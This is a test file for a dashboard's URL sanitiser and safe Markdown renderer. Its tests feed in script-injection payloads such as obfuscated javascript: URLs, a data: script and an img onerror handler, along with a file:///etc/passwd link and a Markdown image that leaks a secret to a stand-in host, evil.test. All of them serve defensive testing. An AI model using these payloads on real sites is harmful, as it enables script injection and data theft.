import { renderToStaticMarkup } from 'react-dom/server';
import { MemoryRouter } from 'react-router';
import { describe, expect, it } from 'vite-plus/test';
import { SafeMarkdown } from './markdown.tsx';
import { safeLink } from './safe-url.ts';

const ORIGIN = 'https://analytics.example.com';
const render = (text: string) =>
  renderToStaticMarkup(
    <MemoryRouter>
      <SafeMarkdown text={text} origin={ORIGIN} />
    </MemoryRouter>,
  );

describe('safeLink', () => {
  it('keeps dashboard paths and same-origin URLs in the app', () => {
    expect(safeLink('/sessions/abc', ORIGIN)).toEqual({ kind: 'internal', to: '/sessions/abc' });
    expect(safeLink(`${ORIGIN}/errors/1?x=1#t`, ORIGIN)).toEqual({
      kind: 'internal',
      to: '/errors/1?x=1#t',
    });
  });

  it('opens other https URLs outside', () => {
    expect(safeLink('https://developer.mozilla.org/x', ORIGIN)).toEqual({
      kind: 'external',
      href: 'https://developer.mozilla.org/x',
    });
  });

  it('refuses every other scheme and trick', () => {
    for (const bad of [
      'javascript:alert(1)',
      'JaVaScRiPt:alert(1)',
      ' javascript:alert(1)',
      'java\tscript:alert(1)',
      'data:text/html,<script>alert(1)</script>',
      'vbscript:x',
      'http://evil.test/',
      '//evil.test/x',
      '/\\evil.test',
      'https://user:pass@evil.test/',
      'file:///etc/passwd',
      '',
      undefined,
    ]) {
      expect(safeLink(bad, ORIGIN), String(bad)).toBeNull();
    }
  });
});

describe('SafeMarkdown', () => {
  it('drops raw HTML and scripts', () => {
    const html = render(
      'Hi <script>alert(1)</script><img src=x onerror=alert(1)> <b onclick="x">b</b>',
    );
    expect(html).not.toMatch(/<script|onerror|onclick|<img|<b /);
    expect(html).toContain('Hi');
  });

  it('never renders images, even from Markdown syntax', () => {
    const html = render('![leak](https://evil.test/pixel?d=secret) after');
    expect(html).not.toContain('<img');
    expect(html).not.toContain('evil.test');
    expect(html).toContain('after');
  });

  it('turns dangerous links into plain text', () => {
    const html = render('[click](javascript:alert(1)) [two](http://evil.test)');
    expect(html).not.toContain('href');
    expect(html).toContain('click');
  });

  it('renders safe links: internal without target, external in a new tab without referrer', () => {
    const html = render('[session](/sessions/s1) and [docs](https://example.org/a)');
    expect(html).toContain('href="/sessions/s1"');
    expect(html).toMatch(
      /href="https:\/\/example\.org\/a" target="_blank" rel="noopener noreferrer nofollow"/,
    );
  });

  it('keeps formatting: lists, code, tables', () => {
    const html = render('- one\n- two\n\n`x`\n\n| a | b |\n|---|---|\n| 1 | 2 |');
    expect(html).toContain('<ul');
    expect(html).toContain('<code');
    expect(html).toContain('<table');
  });
});
